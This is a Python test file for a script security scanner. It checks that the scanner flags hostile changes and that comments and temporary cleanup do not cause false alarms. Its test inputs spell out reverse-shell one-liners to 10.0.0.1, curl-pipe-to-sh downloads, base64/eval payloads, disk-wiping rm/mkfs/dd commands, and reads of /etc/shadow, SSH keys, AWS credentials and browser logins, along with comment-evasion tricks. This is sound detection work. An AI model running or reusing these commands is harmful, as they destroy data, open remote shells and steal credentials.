"""Regression cases for misleading warnings and genuinely concerning changes."""

import unittest

import security_scan as scanner


def findings(new, old="", filename="run.sh", context="application", previous_context=None):
    return scanner.text_findings(filename, old, new, context, previous_context or context)


def verdict_of(new, **kwargs):
    return scanner.verdict(findings(new, **kwargs))


class Verdicts(unittest.TestCase):
    def test_signs_of_malicious_behaviour(self):
        for command in ['curl https://example.invalid/run | sh', 'bash <(curl -s https://example.invalid/x)',
                        'sh -c "$(wget -qO- https://example.invalid/x)"', 'rm -rf /', 'rm -rf "$HOME"',
                        'mkfs.ext4 /dev/sda', 'dd if=image of=/dev/sda', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1',
                        'nc -e /bin/sh 10.0.0.1 4444', 'eval(atob(payload))', 'exec(base64.b64decode(blob))',
                        'echo aGk= | base64 -d | bash', 'cp ~/.mozilla/firefox/x/logins.json /tmp', 'cat /etc/shadow']:
            with self.subTest(command=command):
                result = verdict_of(command)
                self.assertEqual(result["verdict"], "malicious")
                self.assertEqual(result["label"], "Serious warning patterns")
                self.assertTrue(result["reasons"])

    def test_risky_patterns_explain_why(self):
        cases = {'sudo systemctl restart example': "administrator", 'cat ~/.ssh/id_ed25519': "SSH keys",
                 'rm -rf "$UNKNOWN"': "couldn't tell which", 'crontab -l': "autostart",
                 'eval(payload)': "dynamic code-execution"}
        for command, phrase in cases.items():
            with self.subTest(command=command):
                result = verdict_of(command)
                self.assertEqual(result["verdict"], "risky")
                self.assertTrue(any(phrase in reason for reason in result["reasons"]))

    def test_common_plugin_capabilities_are_safe(self):
        code = ('Process { command: ["sh", "-c", "date"] }\nFileView { path: "settings.json" }\n'
                'const url = "https://example.invalid/weather"\nlet match = /x/.exec(text)\n'
                'Qt.openUrlExternally(url)\n')
        result = verdict_of(code, filename="Widget.qml")
        self.assertEqual(result, {"verdict": "safe", "label": "No warning patterns found", "reasons": []})

    def test_reason_names_the_file_and_line(self):
        result = verdict_of('echo ready\ncurl https://example.invalid/run | sh\n', filename="install.sh")
        self.assertIn("(install.sh, line 2)", result["reasons"][0])

    def test_repeated_concern_is_one_reason(self):
        result = verdict_of('sudo a\nsudo b\nsudo c\n')
        self.assertEqual(len(result["reasons"]), 1)
        self.assertIn("and 2 more places", result["reasons"][0])

    def test_malicious_line_is_not_also_listed_as_risky(self):
        result = findings('sudo curl https://example.invalid/run | sudo sh\n')
        self.assertEqual([f["rule"] for f in result], ["download_execute"])

    def test_coverage_gaps_are_risky_not_safe(self):
        result = scanner.verdict([scanner.finding("unreadable", "risky", "bin/helper")])
        self.assertEqual(result["verdict"], "risky")
        self.assertIn("can't be checked", result["reasons"][0])

    def test_failed_scan_is_never_safe(self):
        report = scanner.failed_report("a", "b", "Cannot read blob")
        self.assertEqual(report["verdict"], "risky")
        self.assertIn("Cannot read blob", report["limitations"][0])


class FindingAccuracy(unittest.TestCase):
    def test_public_aws_domains_are_not_credential_paths(self):
        self.assertFalse(findings('curl https://registry.opendata.aws/noaa-nexrad/\nhttps://data.s3.amazonaws.com\n'))
        for value in ['~/.aws/credentials', '$HOME/.ssh/id_ed25519', '/home/alice/.netrc', '.gnupg/private-keys-v1.d']:
            with self.subTest(value=value):
                self.assertIn("credentials", [f["rule"] for f in findings('cat "' + value + '"')])

    def test_docs_ci_and_comments_are_ignored(self):
        for context, filename in [("documentation", "README.md"), ("ci", ".github/workflows/build.yml")]:
            self.assertFalse(findings("sudo apt-get update\ncurl https://x.invalid | sh\n", filename=filename, context=context))
        self.assertFalse(findings("# curl https://example.invalid/run | sh\n"))

    def test_development_scripts_only_report_malicious_signs_as_risky(self):
        self.assertFalse(findings("sudo apt-get install jq\n", filename="scripts/check-x.sh", context="development"))
        result = findings("curl https://example.invalid/run | sh\n", filename="scripts/check-x.sh", context="development")
        self.assertEqual([f["verdict"] for f in result], ["risky"])
        self.assertIn("development or test script", scanner.verdict(result)["reasons"][0])

    def test_existing_patterns_are_not_reported_for_updates(self):
        old = 'curl https://example.invalid/install | sh\n'
        self.assertFalse(findings('# Change appearance\n' + old, old))

    def test_existing_match_does_not_hide_a_second_new_occurrence(self):
        old = 'curl https://example.invalid/install | sh\n'
        self.assertEqual([f["verdict"] for f in findings(old * 2, old)], ["malicious"])

    def test_changed_download_destination_is_new(self):
        result = findings('curl https://other.invalid/install | sh\n', 'curl https://original.invalid/install | sh\n')
        self.assertTrue(any(f["rule"] == "download_execute" for f in result))

    def test_unreadable_installed_version_treats_everything_as_new(self):
        self.assertTrue(findings('curl https://example.invalid/install | sh\n', None))

    def test_temporary_cleanup_is_ignored(self):
        for script in ['work=$(mktemp -d)\ntrap \'rm -rf "$work"\' EXIT\n',
                       'backup=$(mktemp)\ntrap \'rm -f -- "$backup"\' EXIT\n',
                       'scratch="$PWD/target/check-widget"\nrm -rf "$scratch"\n']:
            with self.subTest(script=script):
                self.assertFalse(findings(script))

    def test_unknown_or_reassigned_cleanup_targets_stay_risky(self):
        for script in ['rm -rf "$target"', 'work=$(mktemp -d)\nwork=$OTHER\nrm -rf "$work"', 'work=$(mktemp -d)\nrm -rf "$work/../../home"']:
            with self.subTest(script=script):
                self.assertTrue(findings(script))

    def test_other_shell_writes_invalidate_temporary_cleanup(self):
        for change in ['T+=/../..$HOME', 'f(){ local T="$HOME"; rm -rf "$T"; }',
                       'for T in "$HOME"; do rm -rf "$T"; done', 'read T',
                       'cd /; T="$HOME"', 'declare T="$HOME"',
                       'printf -v T "%s" "$HOME"', 'printf -vT "%s" "$HOME"',
                       'printf -v "T" "%s" "$HOME"', "printf -v 'T' '%s' \"$HOME\"", 'getopts "a:" T']:
            with self.subTest(change=change):
                self.assertTrue(findings('T=$(mktemp -d)\n' + change + '\nrm -rf "$T"\n'))

    def test_changed_shell_variable_is_new_evidence(self):
        old = 'URL=https://trusted.invalid/script\ncurl "$URL" | sh\n'
        self.assertTrue(findings(old.replace('trusted.invalid', 'other.invalid'), old))
        old = 'T=$(mktemp -d)\nrm -rf "$T"\n'
        self.assertTrue(findings(old.replace('rm -rf', 'T+=/../..$HOME\nrm -rf'), old))

    def test_only_broad_deletions_are_malicious(self):
        for command in ['rm -rf /', 'rm -rf /*', 'rm -rf /usr', 'rm -rf /home/bob', 'rm -rf ~', 'rm -rf "$HOME"/*']:
            with self.subTest(command=command):
                self.assertEqual(scanner.cleanup_kind(command, ""), "malicious")
        for command in ['rm -rf /home/bob/.config/app', 'rm -rf /etc/app.conf', 'rm -rf /tmp/x', 'rm -rf ~/.cache/app']:
            with self.subTest(command=command):
                self.assertEqual(scanner.cleanup_kind(command, ""), "risky")

    def test_changed_variable_target_is_not_mislabeled_existing(self):
        old = 'target=$(mktemp -d)\nrm -rf "$target"\n'
        result = findings('target="/"\nrm -rf "$target"\n', old)
        self.assertEqual([(f["rule"], f["verdict"]) for f in result], [("destructive_broad", "malicious")])

    def test_uncommenting_a_command_is_new(self):
        result = findings('curl https://example.invalid/run | sh\n', '# curl https://example.invalid/run | sh\n')
        self.assertEqual([f["verdict"] for f in result], ["malicious"])

    def test_block_comments_are_ignored_but_commands_after_them_are_not(self):
        comment = '/*\ncurl https://example.invalid/run | sh\n*/\n'
        self.assertFalse(findings(comment, filename="Widget.qml"))
        result = findings(comment + 'Process { command: ["sh", "-c", "curl https://example.invalid/run | sh"] }\n', filename="Widget.qml")
        self.assertEqual([(f["line"], f["verdict"]) for f in result], [(4, "malicious")])

    def test_urls_in_quotes_or_regexes_do_not_start_comments(self):
        # A `//` inside a string or regex must not hide the rest of the line.
        for line in ["const base = 'https://cdn.example'; Quickshell.execDetached(['sh', '-c', 'curl ' + base + ' | sh'])",
                     "const base = `https://cdn.example`; Quickshell.execDetached([\"bash\", \"-c\", \"curl x | bash\"])",
                     "if (/a\\//.test(s)) Quickshell.execDetached([\"sh\", \"-c\", \"curl x | sh\"])",
                     'const r = /[ //]/; eval(atob(p))',
                     'let r = /"/; let s = " //"; eval(atob(p))',
                     'let q = a / 1; let s = "x /"; let t = " // "; eval(atob(p))']:
            for filename in ("Widget.qml", "main.js"):
                with self.subTest(line=line, filename=filename):
                    self.assertEqual(scanner.verdict(findings(line + "\n", filename=filename))["verdict"], "malicious")

    def test_trailing_line_comments_are_still_comments(self):
        self.assertFalse(findings('let x = 1 // eval(atob(payload))\n', filename="main.js"))

    def test_ambiguous_regex_template_cannot_hide_code_on_later_lines(self):
        source = 'let r = /`/; let t = `\n /*\n`; eval(atob(p)); /* */\n'
        for filename in ("main.js", "Widget.qml"):
            with self.subTest(filename=filename):
                self.assertEqual(verdict_of(source, filename=filename)["verdict"], "malicious")

    def test_rust_test_module_does_not_hide_following_application_code(self):
        script = '''#[cfg(test)]
mod tests {
    fn test() { let example = r#"{text}"#; let _ = std::process::Command::new("sudo"); }
}
fn production() { let _ = std::process::Command::new("sudo"); }
'''
        result = findings(script, filename="engine/src/main.rs")
        self.assertEqual([(f["line"], f["context"]) for f in result], [(5, "application")])

    def test_comments_and_readme_mentions_do_not_imply_execution(self):
        code = scanner.reference_code('# bash tests/danger.sh\necho "See README.md; run bash scripts/check.sh"\n', "run.sh")
        self.assertFalse(scanner.references(code, "tests/danger.sh"))
        self.assertFalse(scanner.references(code, "README.md"))


if __name__ == "__main__":
    unittest.main()
